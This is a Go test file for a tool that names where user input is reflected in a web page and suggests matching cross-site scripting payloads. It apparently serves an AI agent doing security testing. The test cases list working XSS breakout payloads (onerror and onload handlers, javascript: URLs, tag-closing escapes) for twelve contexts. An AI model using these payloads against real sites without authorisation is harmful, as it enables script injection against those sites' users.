package tools

import (
	"strings"
	"testing"
)

func TestReflectionContext(t *testing.T) {
	script := "osm=1234*5678"
	cases := []struct {
		name, page, wantContext, wantPayload string
	}{
		{"body", `<html><body>Results for <img src=x onerror=` + script + `></body></html>`, "the HTML body", "<img src=x onerror={{osm}}>"},
		{"quoted attribute", `<input value="x` + script + `">`, "a quoted attribute (value)", `"><svg onload={{osm}}>`},
		{"unquoted attribute", `<input value=x` + script + `>`, "an unquoted attribute (value)", "x onmouseover={{osm}}"},
		{"url attribute", `<a href="` + script + `">x</a>`, "a quoted URL attribute (href)", "javascript:{{osm}}"},
		{"script string", `<script>var q = "` + script + `";</script>`, "a script string", `'";{{osm}};//`},
		{"script code", `<script>var q = ` + script + `;</script>`, "script code", ";{{osm}};//"},
		{"json page", `{"q":"` + script + `"}`, "JSON", `","x":"<svg onload={{osm}}>`},
		{"json script", `<script type="application/json">{"q":"` + script + `"}</script>`, "JSON", "</script><svg onload={{osm}}>"},
		{"comment", `<!-- ` + script + ` --><p>x</p>`, "an HTML comment", "--><svg onload={{osm}}>"},
		{"textarea", `<textarea>` + script + `</textarea>`, "a textarea", "</textarea><svg onload={{osm}}>"},
		{"title", `<title>` + script + `</title>`, "a title", "</title><svg onload={{osm}}>"},
		{"style", `<style>.x{content:"` + script + `"}</style>`, "a style element", "</style><svg onload={{osm}}>"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			viewURL := "https://acme.test/search?q={{osm}}"
			if c.name == "body" {
				viewURL = "https://acme.test/search?q=%3Cimg%20src%3Dx%20onerror%3D{{osm}}%3E"
			}
			hint := reflectionHint(c.page, script, viewURL, "")
			if !strings.Contains(hint, "reflected in "+c.wantContext) {
				t.Errorf("hint %q does not name context %q", hint, c.wantContext)
			}
			if !strings.Contains(hint, c.wantPayload) {
				t.Errorf("hint %q does not suggest %q", hint, c.wantPayload)
			}
		})
	}
}

func TestReflectionHintPayloadWrapper(t *testing.T) {
	// The model wrapped the marker in an img tag; the reflection itself is in
	// a quoted attribute, and stepping back over the wrapper must find that.
	page := `<input value="<img src=x onerror=osm=1234*5678>">`
	hint := reflectionHint(page, "osm=1234*5678", "https://acme.test/?q=%3Cimg%20src%3Dx%20onerror%3D{{osm}}%3E", "")
	if !strings.Contains(hint, "a quoted attribute (value)") {
		t.Errorf("hint = %q, want quoted attribute context", hint)
	}
}

func TestReflectionHintDOMSink(t *testing.T) {
	page := `<script>document.write(new URLSearchParams(location.search).get('q'))</script>`
	hint := reflectionHint(page, "osm=1234*5678", "https://acme.test/?q={{osm}}", "")
	if !strings.Contains(hint, "</script><script>{{osm}}</script>") {
		t.Errorf("hint = %q, want context-breaking payload", hint)
	}
	if hint := reflectionHint(`<p>nothing</p>`, "osm=1234*5678", "https://acme.test/?q={{osm}}", ""); hint != "" {
		t.Errorf("hint = %q, want empty", hint)
	}
}
